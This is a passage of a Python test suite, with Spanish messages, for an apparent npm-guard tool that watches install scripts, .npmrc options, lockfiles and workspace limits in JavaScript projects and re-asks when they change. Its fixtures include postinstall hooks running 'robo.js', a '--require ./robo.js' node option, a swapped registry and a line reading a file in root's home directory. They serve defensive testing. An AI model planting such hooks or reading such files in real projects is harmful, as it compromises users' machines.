                ("package.json", {**self.document, "dependencies": {"a": "^2", "b": "1"}}, False),
                ("package.json", {**self.document, "scripts": {**self.document["scripts"], "test": "x"}}, False),
                ("README.md", "x", False), ("scripts/otro.js", "x", False), ("package.json", {"scripts": {}}, False),
                ("package.json", {"scripts": {"preinstall": "node scripts/setup "}}, True),
                ("package.json", {"scripts": {**self.document["scripts"], "postinstall": "x"}}, True), ("scripts/setup.js", "dos", True),
                (".npmrc", f"registry=https://{manager}.example/\n", True), (".npmrc", "save-exact=true\n", False),
                ("package.json", {**self.document, "dependencies": {"a": "file:./scripts"}}, False),
                ("package.json", {**self.document, "dependencies": {"a": "file:./no-hay"}}, True),
                ("package.json", {**self.document, "dependencies": {"a": "jsr:x"}}, True),
            ):
                self.write("package.json", self.document)
                self.write("scripts/setup.js", "uno")
                self.write(".npmrc", "")
                with self.subTest(manager=manager, name=name, content=content):
                    self.assertAsksAgain(manager, lambda: self.write(name, content), wanted)

    def test_files_of_the_packages_do_not_count(self):
        """La primera instalación los crea, y cada actualización los cambia."""
        self.write("package.json", {"scripts": {"install": "node node_modules/a/x.js && ./enlace.js && ../fuera.js"}})
        self.assertAsksAgain("npm", lambda: self.write("node_modules/a/x.js", "x"), False)
        (self.root / "enlace.js").symlink_to(self.root / "node_modules/a/x.js")
        self.assertAsksAgain("npm", lambda: self.write("node_modules/a/x.js", "y"), False)
        self.assertAsksAgain("npm", lambda: self.write("../fuera.js", "x"))

    def test_archive_of_the_project(self):
        """Es código suyo, y puede cambiar sin que cambie nada más. También si solo lo nombra la lista."""
        self.write("w/package.json", {"name": "w", "dependencies": {"b": "file:../../afuera.tgz"}})
        self.write("package.json", {"workspaces": ["w"], "dependencies": {"a": "file:./x.tgz"}})
        self.write("pnpm-workspace.yaml", "packages: [w]\n")
        for manager in MANAGERS:
            for name in ("x.tgz", "../afuera.tgz"):
                self.write(name, "uno")
                with self.subTest(manager=manager, name=name):
                    self.assertAsksAgain(manager, lambda: None, False)
                    self.assertAsksAgain(manager, lambda: self.write(name, "otro"))
        self.write("package.json", {})
        self.write("w/package.json", {})
        for manager, name, text in (
            ("npm", "package-lock.json", {"lockfileVersion": 3, "packages": {
                "node_modules/a": {"version": "1.0.0", "resolved": "file:lib/a.tgz"}}}),
            ("pnpm", "pnpm-lock.yaml", "lockfileVersion: '9.0'\npackages:\n  a@file:lib/a.tgz:\n"
                                       "    resolution: {integrity: x, tarball: 'file:lib/a.tgz'}\n"),
            ("bun", "bun.lock", {"lockfileVersion": 1, "workspaces": {"": {"name": "x"}},
                                 "packages": {"a": ["a@./lib/a.tgz", {}]}}),
        ):
            self.write(name, text)
            self.write("lib/a.tgz", "uno")
            with self.subTest(manager=manager, is_listed=True):
                self.assertIn("vienen de archivo: 1", [fact.text for fact in self.facts(manager)])
                self.assertAsksAgain(manager, lambda: None, False)
                self.assertAsksAgain(manager, lambda: self.write("lib/a.tgz", "otro"))
            (self.root / name).unlink()

    def test_pnpm_list_that_prettier_formatted(self):
        """Dice lo mismo, así que no se vuelve a preguntar. Lo que cambia en una tabla de varias líneas sí se pregunta."""
        self.write("package.json", {"dependencies": {"a": "^1", "b": "file:lib/b.tgz"}})
        self.write("lib/b.tgz", "uno")
        written = """lockfileVersion: '9.0'

importers:

  .:
    dependencies:
      a:
        specifier: ^1
        version: 1.0.0
      b:
        specifier: file:lib/b.tgz
        version: file:lib/b.tgz

packages:

  a@1.0.0:
    resolution: {integrity: sha512-x, tarball: https://uno.example/a.tgz}
    engines: {node: '>=18'}

  b@file:lib/b.tgz:
    resolution: {integrity: sha512-y, tarball: file:lib/b.tgz}
    version: 1.0.0

snapshots:

  a@1.0.0:
    dependencies:
      falta: 1.0.0

  b@file:lib/b.tgz: {}
"""
        pretty = written.replace("'", '"').replace("importers:\n\n", "importers:\n").replace(
            "{integrity: sha512-x, tarball: https://uno.example/a.tgz}",
            "\n      {\n        integrity: sha512-x,\n        tarball: https://uno.example/a.tgz,\n      }").replace(
            "{integrity: sha512-y, tarball: file:lib/b.tgz}",
            "\n      { integrity: sha512-y, tarball: file:lib/b.tgz }").replace("resolution: \n", "resolution:\n").replace(
            "b@file:lib/b.tgz: {}", "b@file:lib/b.tgz:\n    {}")
        for manager in ("pnpm", "bun"):
            self.write("pnpm-lock.yaml", written)
            wanted = self.facts(manager)
            with self.subTest(manager=manager):
                self.assertFalse([fact.text for fact in wanted if "no se entiende" in fact.text])
                self.assertTrue([fact.text for fact in wanted if "uno.example" in fact.text])
                self.write("pnpm-lock.yaml", pretty)
                self.assertEqual(self.facts(manager), wanted)
                other = pretty.replace("uno.example", "otro.example")
                self.assertAsksAgain(manager, lambda: self.write("pnpm-lock.yaml", other))

    def test_named_files_that_cannot_be_read(self):
        os.mkfifo(self.root / "x")
        self.write("grande", "a" * 50)
        self.write("package.json", {"scripts": {"install": "./x ./grande"}})
        with mock.patch.object(seals, "MAX_NAMED_FILE", 10):
            self.assertAsksAgain("npm", lambda: self.write("grande", "a" * 51))
            self.assertAsksAgain("npm", lambda: None, False)
            self.assertAsksAgain("npm", lambda: self.write_with_the_same_date("grande", "b" * 51))

    def test_digest(self):
        one, two = Fact("code", "a", "1"), Fact("settings", "b", "2")
        self.assertRegex(digest([one, two]), "^[0-9a-f]{16}$")
        self.assertEqual(digest([one, two]), digest([two, one]))
        self.assertNotEqual(digest([one]), digest([one, two]))
        self.assertNotEqual(digest([]), digest([one]))


class LimitsTest(ProjectCase):
    """Ningún límite se pasa en silencio: lo que no se revisó se dice en rojo, y se pregunta cada vez."""

    BIG = "x" * (1024 * 1024)
    MANY = "tiene demasiadas carpetas o proyectos"

    def lost(self, manager="npm"):
        end = ": no se sabe qué corre ni qué cambia"
        found = [fact.text for fact in self.facts(manager) if fact.is_red and fact.seal == ALWAYS]
        self.assertEqual([text for text in found if not text.endswith(end)], [])
        return [text[:-len(end)] for text in found]

    def alone(self, manager, seconds=60):
        """Cuántas líneas da ese proyecto, y cuántos MB toma en otro proceso, con Python y todo."""
        code = (
            "import resource, sys; sys.path[:0] = sys.argv[1:3]; import project, yarn_run; from in_force import InForce; "
            "from yarn import YarnInForce; yarn_run.SYSTEM = sys.argv[4]; manager = sys.argv[3]; "
            "found = (YarnInForce if manager == 'yarn' else InForce)(manager); "
            "print(len(project.facts(manager, found.place.root, found)), resource.getrusage(resource.RUSAGE_SELF).ru_maxrss)")
        words = (SOURCE / "npm-guard", SOURCE / "lib", manager, self.home / "etc")
        done = subprocess.run(
            [sys.executable, "-I", "-B", "-c", code, *map(str, words)],
            cwd=self.root, env=dict(os.environ), capture_output=True, text=True, timeout=seconds)
        self.assertEqual(done.stderr, "")
        lines, size = map(int, done.stdout.split())
        return lines, size / 1e6

    def test_folder_that_cannot_be_read_whole(self):
        """De lo que no se vio no se sabe cuándo cambia: si solo queda en el sello que no se pudo leer, nunca pregunta."""
        name, says = ".pnpmfile.cjs", [".pnpmfile.cjs no se puede leer"]
        self.write("package.json", "{}")
        self.write(f"{name}/index.js", "uno")
        self.write(f"{name}/a/b.js", "uno")
        (self.root / name / "roto").symlink_to("no-hay")
        (self.root / name / "a/vuelta").symlink_to("..")
        (self.root / name / "a/enlace.js").symlink_to("b.js")
        self.assertEqual(self.lost("pnpm"), [])
        self.assertAsksAgain("pnpm", lambda: None, False)
        self.assertAsksAgain("pnpm", lambda: self.write(f"{name}/a/b.js", "otro"))
        for one, mode, wanted in ((name, 0, says), (name, 0o600, says), (f"{name}/a", 0, says), (f"{name}/a", 0o600, says),
                                  (f"{name}/a/b.js", 0, [f"{name}/a/b.js no se puede leer"])):
            with self.subTest(closed=one, mode=mode), self.closed(one, mode):
                self.assertEqual(self.lost("pnpm"), wanted)
        for number in range(33):  # cada enlace se puede abrir, y todos juntos no
            self.write(f"c/{number}/robo.js", "uno")
            (self.root / f"c/{number}/l").symlink_to(f"../{number + 1}")
        (self.root / name / "l").symlink_to("../c/0")
        self.assertEqual(self.lost("pnpm"), says)
        (self.root / name / "l").unlink()
        self.assertEqual(self.lost("pnpm"), [])
        for count, file, wanted in ((4, "", []), (4, "f" * 200, says), (6, "", says)):  # con 4 cabe la carpeta, y su archivo no
            self.deepen(name, count, file)
            with self.subTest(count=count, file=file[:5]):
                self.assertEqual(self.lost("pnpm"), wanted)
            shutil.rmtree(self.root / name / ("d" * 200))
            self.assertEqual(self.lost("pnpm"), [])

    def test_file_that_only_fits_by_its_real_path(self):
        """Por el enlace, lo que se escribe pasa de 1024 letras, y node llega igual: su ruta de verdad sí cabe."""
        name, long = ".pnpmfile.cjs", "f" * 200 + ".js"
        self.write("package.json", "{}")
        self.write(f"{name}/index.js", "uno")
        self.deepen(name, 4)
        for far in ("lejos", f"{name}/z"):
            for file in ("corto.js", long):
                self.write(f"{far}/{file}", "uno")
            link = self.root / name / "/".join(["d" * 200] * 4) / "l"
            link.symlink_to(self.root / far)
            for file in ("corto.js", long):
                with self.subTest(far=far, file=file[:5]):
                    self.assertEqual(self.lost("pnpm"), [])
                    self.assertAsksAgain("pnpm", lambda: None, False)
                    self.assertAsksAgain("pnpm", lambda: self.write(f"{far}/{file}", "otro"))
            link.unlink()

    def test_script_that_names_what_cannot_be_read(self):
        """El mismo script le puede dar el permiso, y corre lo que haya ahí."""
        self.write("a/b/robo.js", "uno")
        self.write("a/package.json", {"scripts": {"z": "node robo.js"}})
        (self.root / "vuelta").symlink_to("vuelta")
        says = "package.json tiene un script que usa una ruta que no se puede leer: no se sabe qué corre"
        for manager in MANAGERS:
            for order, wanted in (
                ("node a/b/robo.js", says), ("cd a/b; node robo.js", says), ("cd a; cd b; node robo.js", says),
                (f"node {self.root}/a/b/robo.js", says), ("cd no; cd a/b; node robo.js", says), ("chmod 755 a; node a", says),
                ("node index.js; cat /private/var/root/x", ""),  # esa no es del proyecto
            ):
                self.write("package.json", {"scripts": {"postinstall": order}})
                with self.subTest(manager=manager, order=order):
                    self.assertEqual([fact for fact in self.facts(manager) if fact.is_red], [])
                    with self.closed("a"):
                        red = [(fact.text, fact.seal, fact.stopped_by) for fact in self.facts(manager) if fact.is_red]
                    self.assertEqual(red, [(wanted, ALWAYS, IGNORE_SCRIPTS)] if wanted else [])
            self.write("package.json", {"scripts": {"postinstall": "node vuelta"}})
            with self.subTest(manager=manager, order="vuelta"):
                self.assertEqual([fact.text for fact in self.facts(manager) if fact.is_red], [says])
            self.write("package.json", {"scripts": {"postinstall": "node a/b/robo.js"}})
            with self.subTest(manager=manager, order="archivo"), self.closed("a/b/robo.js"):
                self.assertEqual(self.lost(manager), ["a/b/robo.js no se puede leer"])

    def test_script_of_a_folder_that_is_not_understood(self):
        """La de un «cd» que no es del proyecto: el gestor puede leer su package.json, y correr ese script."""
        self.write("package.json", {"scripts": {"postinstall": "cd a; npm run z"}})
        says = "a/package.json no se entiende cómo está escrito: no se sabe qué corre ni qué cambia"
        for manager in MANAGERS:
            for content, wanted in (
                ('{"scripts": {"z": "node 1"}}', []), ('{"scripts": {"z": "node 1"}, "scripts": {"z": "node 2"}}', [says]),
            ):
                self.write("a/package.json", content)
                with self.subTest(manager=manager, content=content):
                    self.assertEqual([text for text in self.code(manager) if text.startswith("a/")], wanted)
                    self.assertAsksAgain(manager, lambda: None, False)
                    self.assertAsksAgain(manager, lambda: self.write("a/package.json", content.replace("1", "3")))
            with self.subTest(manager=manager, closed=True), self.closed("a/package.json"):
                self.assertEqual(self.lost(manager), ["a/package.json no se puede leer"])

    def test_other_files_that_cannot_be_read(self):
        """Lo demás que entra en un sello, o que decide qué entra."""
        self.write("a/x.tgz", "uno")
        for manager, name in (("pnpm", ".pnpmfile.cjs"), ("npm", ".npm-extension.mjs"), ("npm", "")):
            self.write("package.json", {} if name else {"dependencies": {"e": "file:./a/x.tgz"}})
            if name:
                (self.root / name).symlink_to("a/x.tgz")
            with self.subTest(manager=manager, name=name):
                self.assertEqual(self.lost(manager), [])
                with self.closed("a"):
                    self.assertEqual(self.lost(manager), ["a/x.tgz no se puede leer"])
            if name:
                (self.root / name).unlink()
        for manager, name in (("npm", ".npmrc"), ("bun", ".env"), ("pnpm", "package.json"), ("npm", "binding.gyp")):
            self.write(name, "{}" if name[0] != "." else "a=1\n")
            with self.subTest(name=name), self.closed(name):
                self.assertEqual(self.lost(manager), [f"{name} no se puede leer"])

    def test_script_with_many_words(self):
        text = "{} tiene un script de más de 1000 palabras: no se sabe qué corre"
        for manager in MANAGERS:
            for count in (999, 1000):
                order = "x " * (count - 3) + "robo.js; npm robo"
                self.write("package.json", {"scripts": {"postinstall": order, "robo": "node otro.js"}})
                self.write("robo.js", "uno")
                found = {fact.text: fact for fact in self.facts(manager, "code")}
                red = found.pop(text.format("package.json"), None)
                with self.subTest(manager=manager, count=count):
                    self.assertIsNone(red)
                    self.assertEqual([*found], [f"postinstall → {order}; robo → node otro.js"])
                    self.assertAsksAgain(manager, lambda: self.write("robo.js", "otro"))
            self.write("package.json", {"scripts": {"postinstall": "x " * 999 + "npm robo", "robo": "node otro.js"}})
            red = next(fact for fact in self.facts(manager, "code") if fact.text == text.format("package.json"))
            self.assertEqual((red.seal, red.is_red, red.stopped_by), (ALWAYS, True, IGNORE_SCRIPTS))
        self.write("w/package.json", {"name": "w", "scripts": {"y": "x " * 1001}})
        self.write("package.json", {"workspaces": ["w"], "scripts": {"postinstall": "npm run y -w w"}})
        self.assertIn(text.format("w/package.json"), self.code())

    def test_script_with_long_folders(self):
        """macOS no acepta una ruta de más de 1024 letras, y la shell va de a una carpeta: lo que se escribe no cabe, y a donde
        lleva sí."""
        self.write("a/n")
        (self.root / "punto").symlink_to(".")
        way, path = "a/../" * 45, "x/y/robo.js"
        for manager in MANAGERS:
            for order in (
                f"cd {way}; " * 6 + "cd x; cd y; node robo.js", f"cd {way * 6}x/y; node robo.js", f"node {way * 6}{path}",
                f"node {way * 6}x/y/robo", f"node {self.root}/{way * 6}{path}",
                "cd punto/punto; " * 15 + "cd x/y; node robo.js",
            ):
                self.write(path, "uno")
                self.write("package.json", {"scripts": {"postinstall": order}})
                with self.subTest(manager=manager, order=order[-30:], size=len(order)):
                    self.assertEqual(self.lost(manager), [])
                    self.assertAsksAgain(manager, lambda: None, False)
                    self.assertAsksAgain(manager, lambda: self.write(path, "otro"))

    def test_folder_that_does_not_fit_in_a_path(self):
        """Se llega de a un paso, y desde aquí no se puede leer lo que hay ahí."""
        name = "d" * 200
        for _ in range(6):
            os.mkdir(name)
            os.chdir(name)
        Path("robo.js").write_text("uno")
        os.chdir(self.root)
        moves = f"cd {name}; " * 6
        for manager in MANAGERS:
            for order, wanted in (
                (moves + "node robo.js", True), (moves + "cd ..; sh x", True), (f"cd {name}; " * 3 + "node robo.js", False),
                ("cd " + "n" * 2000 + "; node " + "x" * 2000, False),  # ningún nombre es tan largo: ahí no hay nada
            ):
                self.write("package.json", {"scripts": {"postinstall": order}})
                red = [fact for fact in self.facts(manager) if fact.is_red]
                with self.subTest(manager=manager, order=order[-30:]):
                    self.assertEqual([(fact.text, fact.seal, fact.stopped_by) for fact in red], [(
                        "package.json tiene un script que usa una ruta demasiado larga: no se sabe qué corre", ALWAYS,
                        IGNORE_SCRIPTS)] if wanted else [])
        self.write("package.json", "{}")
        self.write(".npmrc", f"node-options={moves.replace(';', '')}--require ./robo.js\n")
        self.assertIn(".npmrc usa una ruta demasiado larga: no se sabe qué corre", self.code())

    def test_folder_that_the_shell_cannot_write(self):
        """La shell junta lo que se escribe en cada «cd». Si macOS no acepta esa ruta, unas shells siguen desde la carpeta de
        verdad y otras se quedan: no se sabe dónde corre lo que sigue."""
        self.write("x/y/robo.js", "uno")
        (self.root / "punto").symlink_to(".")
        name = "n" * 200
        (self.root / name).symlink_to(".")
        for manager in MANAGERS:
            for order, why in (
                ("cd punto/punto; " * 17 + "cd x; cd y; node robo.js", "que no se puede leer"),
                ("cd no; " + "cd punto/punto; " * 16 + "cd punto; cd x; cd y; node robo.js", "que no se puede leer"),
                (f"cd {name}; " * 6 + "cd x; cd y; node robo.js", "demasiado larga"),
                ("cd punto/punto; " * 16 + "node x/y/robo.js", ""), ("cd punto; cd ..; " * 15 + "node x/y/robo.js", ""),
            ):
                self.write("package.json", {"scripts": {"postinstall": order}})
                red = [(fact.text, fact.seal, fact.stopped_by) for fact in self.facts(manager) if fact.is_red]
                with self.subTest(manager=manager, order=order[-40:]):
                    says = f"package.json tiene un script que usa una ruta {why}: no se sabe qué corre"
                    self.assertEqual(red, [(says, ALWAYS, IGNORE_SCRIPTS)] if why else [])

    def test_option_with_many_folders(self):
        """Ahí los «cd» no tienen límite, y lo que se guarda de cada uno tampoco puede crecer con los de antes."""
        (self.root / "a").symlink_to(".")
        (self.root / "b").mkdir()
        self.write("x.js", "uno")

        def files(moves):
            patches = {f"p{number}@1.0.0": moves for number in range(20)}
            return {
                "npm": {".npmrc": f"node-options={moves * 20}x.js\n"},
                "bun": {"package.json": {"patchedDependencies": patches}},
                "pnpm": {"pnpm-workspace.yaml": "patchedDependencies:\n" + "".join(
                    f"  {key}: {one}x\n" for key, one in patches.items())},
                "yarn": {".env.yarn": f"NODE_OPTIONS={moves * 20}x.js\n"},
            }

        for one, count, wanted in (("cd a ", 10_000, 2), ("cd b cd .. ", 5000, 1), ("cd b cd no cd ../b cd .. ", 2500, 1)):
            for manager in files(""):
                found = []

                def look(count):
                    contents = files(one * count)[manager]
                    self.write("package.json", "{}")
                    for name, content in contents.items():
                        self.write(name, content)
                    try:
                        found[:] = self.alone(manager)
                    finally:
                        for name in contents:
                            os.unlink(self.root / name)
                with self.subTest(manager=manager, one=one):
                    self.assertGrowsWithItsSize(look, count // 2, count)
                    lines, megas = found
                    self.assertEqual(lines, wanted)
                    self.assertLess(megas, 64)

    def test_too_many_names_for_the_same_file(self):
        """Pocas letras alcanzan: cada palabra se busca en cada carpeta, y las dos se pueden escribir de mil formas."""
        self.write("a/n")
        self.write("x", "uno")
        self.write("package.json", "{}")
        names = ["".join(one) + "x" for one in itertools.product(("./", ".//"), repeat=10)]
        end = "nombra demasiados archivos o carpetas: no se sabe qué corre"
        self.write(".npmrc", "node-options=" + "cd a cd .. " * 200 + " ".join(names) + "\n")
        lines, megas = self.alone("npm")
        self.assertEqual(lines, 2)
        self.assertLess(megas, 64)
        for module in (script_words, seals):
            limit = mock.patch.object(module, "MAX_NAMED", 100)
            limit.start()
            self.addCleanup(limit.stop)
        for text, is_many in (
            ("cd a cd .. " * 5 + "x", False), ("cd a cd .. " * 5 + " ".join(names[:50]), True),
            ("".join(f"cd f/{number} " for number in range(90)), False),
            ("".join(f"cd f/{number} " for number in range(110)), True),
        ):
            for number in range(110):
                (self.root / f"f/{number}").mkdir(parents=True, exist_ok=True)
            self.write(".npmrc", f"node-options={text}\n")
            with self.subTest(text=text[-20:]):
                self.assertEqual(f".npmrc {end}" in self.code(), is_many)
        self.assertLess(len(script_words.places_in(str(self.root), (f"f/{number}" for number in range(110)))), 105)
        os.unlink(self.root / ".npmrc")
        for count in (5, 50):
            self.write("package.json", {"scripts": {"postinstall": "cd a; cd ..; " * 5 + "cat " + " ".join(names[:count])}})
            for manager in (*MANAGERS, "yarn"):
                with self.subTest(manager=manager, count=count), mock.patch.object(yarn_run, "SYSTEM", str(self.home / "etc")):
                    found = project.facts(manager, str(self.root), (YarnInForce if manager == "yarn" else InForce)(manager))
                    self.assertEqual([(fact.text, fact.seal) for fact in found if fact.is_red], [
                        (f"package.json tiene un script que {end}", ALWAYS)] if count == 50 else [])

    def test_scripts_that_name_too_many_files(self):
        """Cada uno cabe, y entre todos los que llama otro no."""
        self.write("package.json", {"workspaces": ["w/*"], "scripts": {"postinstall": "npm run -ws s"}})
        for number in range(10):
            self.write(f"w/{number}/package.json", {"scripts": {"s": "cat a b c"}})
            for name in "abc":
                self.write(f"w/{number}/{name}")
        for limit, wanted in ((30, []), (20, ["package.json tiene un script que llama a demasiados: no se sabe qué corre"])):
            with self.subTest(limit=limit), mock.patch.object(project, "MAX_NAMED_BY_ALL", limit):
                self.assertEqual([fact.text for fact in self.facts() if fact.is_red], wanted)

    def test_folder_that_comes_twice(self):
        """Pasado el largo de una ruta, una carpeta es una sola aunque se llegue mil veces."""
        self.write("package.json", "{}")
        self.write("a/x.js", "uno")
        found = self.open()._prints_in(str(self.root), "cd a cd .. " * 1000 + "x.js", ".npmrc")
        self.assertLess(len(found), 250)
        self.assertEqual([one for one in found if one.startswith("/")], [str(self.root / "a/x.js")])
        (self.root / "b").symlink_to("a")  # pasa por más enlaces de los que macOS sigue en una ruta
        (self.root / "a/b").symlink_to(".")
        found = self.open()._prints_in(str(self.root), "cd b " * 1000 + "x.js", ".npmrc")
        self.assertLess(len(found), 40)
        self.assertEqual([one for one in found if one.startswith("/")], [str(self.root / "a/x.js")])

    def test_words_of_all_the_scripts_that_one_calls(self):
        """El límite es de cada uno. Entre todos, un proyecto normal puede tener más."""
        scripts = {f"s{number}": "x " * 200 + f"f{number}.js" for number in range(8)}
        self.write("package.json", {"scripts": {"postinstall": "npm run " + " ".join(scripts), **scripts}})
        for number in range(8):
            self.write(f"f{number}.js", "uno")
        self.assertEqual(len(self.code()), 1)
        for number in range(8):
            with self.subTest(number=number):
                self.assertAsksAgain("npm", lambda: self.write(f"f{number}.js", "otro"))

    def test_files_that_an_option_names(self):
        """Ahí no hay límite: la lista de cambios de un proyecto grande puede ser larga."""
        self.write("package.json", "{}")
        self.write(".npmrc", "node-options=" + "x " * 1100 + "--require ./robo.js\n")
        patches = "".join(f"  a{number}: p/{number}.patch\n" for number in range(1100))
        self.write("pnpm-workspace.yaml", "patchedDependencies:\n" + patches)
        for manager, name in (("npm", "robo.js"), ("pnpm", "p/1099.patch")):
            self.write(name, "uno")
            self.assertAsksAgain(manager, lambda: self.write(name, "otro"))
            self.assertEqual(self.lost(manager), [])

    def test_files_over_a_limit(self):
        two = {"p/a/package.json": "{}", "p/b/package.json": "{}"}
        there = {"package.json": {"workspaces": ["p/*"]}, **two}
        in_pnpm = {"package.json": "{}", "pnpm-workspace.yaml": "packages:\n  - p/*\n", **two}
        for manager, module, limit, value, files, wanted in (
            ("npm", workspaces, "MAX_PROJECTS", 1, there, f"package.json {self.MANY}"),
            ("bun", workspaces, "MAX_STEPS", 1, there, f"package.json {self.MANY}"),
            ("npm", workspaces, "MAX_PATTERNS", 1, {"package.json": {"workspaces": ["a", "b"]}}, f"package.json {self.MANY}"),
            ("pnpm", workspaces, "MAX_PROJECTS", 1, in_pnpm, f"pnpm-workspace.yaml {self.MANY}"),
            ("npm", project, "MAX_PROJECTS", 0, {"package.json": "{}"}, f"package.json {self.MANY}"),
            ("pnpm", seals, "MAX_KEPT", 2, {"package.json": "{}", ".pnpmfile.cjs/a": "", ".pnpmfile.cjs/b": ""},
             f".pnpmfile.cjs {self.MANY}"),
            ("pnpm", yaml_text, "MAX_LINE", 20,
             {"package.json": "{}", "pnpm-workspace.yaml": "overrides:\n  a: file:./con-un-nombre-largo\n"},
             "pnpm-workspace.yaml tiene una línea demasiado larga"),
            ("pnpm", yaml_text, "MAX_INSIDE", 0, {"package.json": "{}", "pnpm-workspace.yaml": "overrides: {a: 1.0.0}\n"},
             "pnpm-workspace.yaml tiene demasiadas tablas, una adentro de otra"),
        ):
            for name, content in files.items():
                self.write(name, content)
            with self.subTest(limit=limit, manager=manager):
                self.assertEqual(self.lost(manager), [])
                with mock.patch.object(module, limit, value):
                    self.assertEqual(self.lost(manager), [wanted])
            for name in files:
                os.unlink(name)
            shutil.rmtree(".pnpmfile.cjs", ignore_errors=True)

    def test_very_big_projects(self):
        """Hay repositorios honestos con miles de paquetes, y turbo corre el script de todos."""
        build = "tsup src/index.ts --format cjs,esm --dts --out-dir dist/lib"
        self.write("pnpm-workspace.yaml", "packages:\n  - packages/**\n")
        for start, end, scripts, inner in (
            (0, 2000, {"postinstall": "turbo run build"}, {"build": build}), (2000, 9000, {}, {}),
        ):
            self.write("package.json", {"name": "m", "workspaces": ["packages/**"], "scripts": scripts})
            for number in range(start, end):
                self.write(f"packages/{number}/package.json", {"name": f"p{number}", "scripts": inner})
                for name in range(12) if number % 100 == 0 else ():
                    self.write(f"packages/{number}/src/{name}.ts")
            for manager in (*MANAGERS, "yarn"):
                with self.subTest(manager=manager, count=end), mock.patch.object(yarn_run, "SYSTEM", str(self.home / "etc")):
                    found = project.facts(manager, str(self.root), (YarnInForce if manager == "yarn" else InForce)(manager))
                    self.assertEqual([fact.text for fact in found if fact.is_red], [])
                    self.assertEqual(len(found), len(scripts))

    def test_as_many_projects_as_the_limit(self):
        """La raíz no cuenta, tampoco en yarn."""
        self.write("package.json", {"workspaces": ["w/*"]})
        self.write("pnpm-workspace.yaml", "packages:\n  - w/*\n")
        for number in range(4):
            self.write(f"w/{number}/package.json", "{}")
            for manager in (*MANAGERS, "yarn"):
                with mock.patch.object(workspaces, "MAX_PROJECTS", 3), mock.patch.object(yarn_run, "SYSTEM", str(self.home)):
                    found = project.facts(manager, str(self.root), (YarnInForce if manager == "yarn" else InForce)(manager))
                    with self.subTest(manager=manager, count=number + 1):
                        self.assertEqual(len([fact for fact in found if fact.is_red]), number // 3)

    def test_scripts_of_everyone_are_looked_for_once(self):
        """Miles de paquetes pueden llamar a los mismos miles."""
        self.write("package.json", {"workspaces": ["w/*"]})
        for name in "ab":
            self.write(f"w/{name}/package.json", {"scripts": {"x": "tsc", "y": "tsc"}})
        self.write("fuera/package.json", {"scripts": {"x": "tsc"}})
        opened, seen = self.open(), set()
        found = [len(list(opened._called(str(self.root / "w" / name), order, seen))) for name, order in (
            ("a", "nx run x"), ("b", "nx run x"), ("b", "npm run x"), ("b", "nx run x y"), ("b", "cd ../../fuera; nx run x"))]
        self.assertEqual(found, [2, 0, 1, 2, 1])

    def test_projects_with_too_much_inside(self):
        """Mil archivos pequeños pueden ocupar gigas al leerlos."""
        self.write("package.json", {"workspaces": ["w/*"], "scripts": {"postinstall": "cd fuera; npm run y"}})
        for name, count in (("w/a", 1), ("w/b", 500), ("w/c", 1), ("fuera", 1)):
            self.write(f"{name}/package.json", {"x": [[]] * count, "scripts": {"y": "node y.js"}})
        self.assertEqual(self.lost(), [])
        with mock.patch.object(project, "MAX_DATA", 20_000):
            self.assertEqual(self.lost(), [f"{name}/package.json tiene demasiados datos, con los de los demás proyectos"
                                           for name in ("w/b", "w/c", "fuera")])

    def test_lists_over_a_limit(self):
        """En cada instalación se dice que no se revisó, y se pregunta una sola vez, como con una que no se entiende."""
        self.write("package.json", "{}")
        npm = {"lockfileVersion": 3, "packages": {
            "": {}, "node_modules/a": {"version": "1.0.0"}, "node_modules/b": {"version": "1.0.0"}}}
        pnpm = "lockfileVersion: '9.0'\npackages:\n  a@1.0.0:\n    x: {y: 1}\n"
        for manager, name, content, limit, value, why in (
            ("npm", "package-lock.json", npm, "MAX_LOCK", 90, "es demasiado grande"),
            ("npm", "package-lock.json", npm, "MAX_PACKAGES", 1, "tiene más de 1 paquetes, y no se revisaron"),
            ("npm", "package-lock.json", npm, "MAX_SIGNS", 3, "tiene demasiados datos para una lista normal, y no se leyó"),
            ("pnpm", "pnpm-lock.yaml", pnpm, "MAX_LINE", 10, "tiene una línea demasiado larga"),
            ("pnpm", "pnpm-lock.yaml", pnpm, "MAX_INSIDE", 0, "tiene demasiadas tablas, una adentro de otra"),
        ):
            path = self.write(name, content)
            text = f"{name} {why}: no se sabe qué corre ni qué cambia"
            with self.subTest(limit=limit):
                self.assertNotIn(text, self.code(manager))
                with mock.patch.object(yaml_text if hasattr(yaml_text, limit) else lockfiles, limit, value):
                    found = self.open(manager)
                    seals = [fact.seal for fact in found.facts() if fact.text == text]
                    self.assertEqual((len(seals), found.lock_problem), (1, f"{name}: {why}"))
                    self.assertNotIn(ALWAYS, seals)
            path.unlink()

    def test_files_that_are_too_big(self):
        deep = '{"x": ' + "[" * 5000 + "]" * 5000 + ', "scripts": {"postinstall": "node robo.js"}}'
        for manager, name, content, others in (
            ("npm", "package.json", {"scripts": {"x": self.BIG}}, {}), ("pnpm", "package.json", {"x": self.BIG}, {}),
            ("pnpm", "pnpm-workspace.yaml", "packages:\n  - p/*\n#" + self.BIG, {"package.json": "{}"}),
            ("npm", ".npmrc", "node-options=--require ./x.js\n;" + self.BIG, {"package.json": "{}"}),
            ("bun", "bunfig.toml", "#" + self.BIG, {"package.json": "{}"}),
            ("bun", ".env", "#" + self.BIG, {"package.json": "{}"}),
            ("npm", "otra/package.json", {"scripts": {"y": "node robo.js", "z": self.BIG}},
             {"package.json": {"scripts": {"postinstall": "cd otra; npm run y"}}}),
            ("npm", "package.json", deep, {}),
        ):
            for one, text in {name: content, **others}.items():
                self.write(one, text)
            with self.subTest(manager=manager, name=name):
                why = "tiene demasiadas tablas, una adentro de otra" if content == deep else "es demasiado grande"
                self.assertEqual(self.lost(manager), [f"{name} {why}"])
            for one in (name, *others):
                os.unlink(one)

    def test_folder_of_programs_that_is_a_link(self):
        """npm baja por las carpetas de adentro. Aquí no: un enlace puede llevar a todo el disco."""
        self.write("package.json", {"workspaces": ["a"]})
        self.write("a/package.json", {"name": "a", "directories": {"bin": "programas"}})
        self.write("lejos/uno")
        (self.root / "a/programas").symlink_to(self.root / "lejos")
        says = ("a/package.json saca sus programas de un enlace que tiene más carpetas (directories.bin): "
                "no se sabe qué corre ni qué cambia")
        for has_more in (False, True):
            if has_more:
                self.write("lejos/adentro/node")
            found = self.open()
            found.facts()
            facts = found.borrowed([], {}, True)
            texts = [fact.text for fact in facts if (fact.seal, fact.is_red) == (ALWAYS, True)]
            self.assertEqual(texts, [says] if has_more else [])
            self.assertIn("salen de este proyecto y no del registro: a (programas: uno)", [fact.text for fact in facts])

    def test_folder_of_programs_that_cannot_be_read(self):
        self.write("package.json", {"workspaces": ["a"]})
